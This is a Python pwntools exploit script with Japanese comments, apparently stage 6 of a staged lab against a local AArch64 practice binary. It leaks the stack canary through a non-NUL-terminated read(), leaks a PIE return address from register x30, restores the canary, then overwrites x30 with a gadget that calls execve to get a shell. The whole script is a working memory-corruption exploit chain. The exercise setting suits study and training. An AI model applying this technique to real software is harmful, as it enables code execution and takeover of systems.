"""read() の非 NUL 終端でカナリアを戻し、x30 から PIE を漏らす（Lv6）。"""

from .common import *

from . import marker as stage_marker

def main() -> bool:
    """read() 版: canary を漏らして戻し、x30 から PIE を漏らし、乗っ取る。

    1) 257 バイト（LSB を 0x41）で canary[1..7] を漏らす
    2) 272 バイト（LSB を非ゼロのまま、x29 を 'B'*8 で埋める）で puts を x30 まで届かせ、
       x30（= main+0xc への戻り先 = PIE）を漏らす。x29 の上位ゼロで puts が止まるのを避けるのが要点
    3) 257 バイトを 0x00 終端で送って canary の LSB を戻す
    4) canary を保ったまま x30 を gadget に差し替えて execve
    """
    elf = ELF(binary("hello_aarch64_read"), checksec=False)
    win_off = elf.symbols["gadget_exec_cmd_lv6"]

    for attempt in range(1, 21):
        io = process(binary("hello_aarch64_read"), stdout=PIPE)
        try:
            io.send(b"A" * 256 + b"\x41")          # 1) canary[1..7]
            out = recv_leak(io)
            # 39/40bit VA（0x7f... の 5B）と 48bit VA（0xffff... の 6B）の両方を受ける
            if len(out) < 269:
                continue
            canary = b"\x00" + out[257:257 + 7]

            io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)   # 2) x30 まで届かせる
            out2 = recv_leak(io)
            l2 = out2[272:]
            if len(l2) < 5:
                continue
            pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
            if pie & 0xFFF or pie == 0:
                continue

            io.send(b"A" * 256 + b"\x00")          # 3) canary の LSB を戻す
            recv_leak(io)

            io.send(b"A" * 256 + canary + b"B" * 8 + p64(pie + win_off))   # 4) 乗っ取り
            io.shutdown("send")
            try:
                out3 = io.recvall(timeout=5).decode(errors="replace")
            except (EOFError, OSError):
                out3 = ""
            log.success(f"canary={canary.hex()} pie={pie:#x} (attempt {attempt})")
            print(out3[-OUT_TAIL:])
            return stage_marker(6) in out3
        finally:
            io.close()
    log.failure("20 回試しても read() リーク経由でシェルに届かなかった")
    return False


def run() -> bool:
    """段階を実行して成否を返す。"""
    return main()
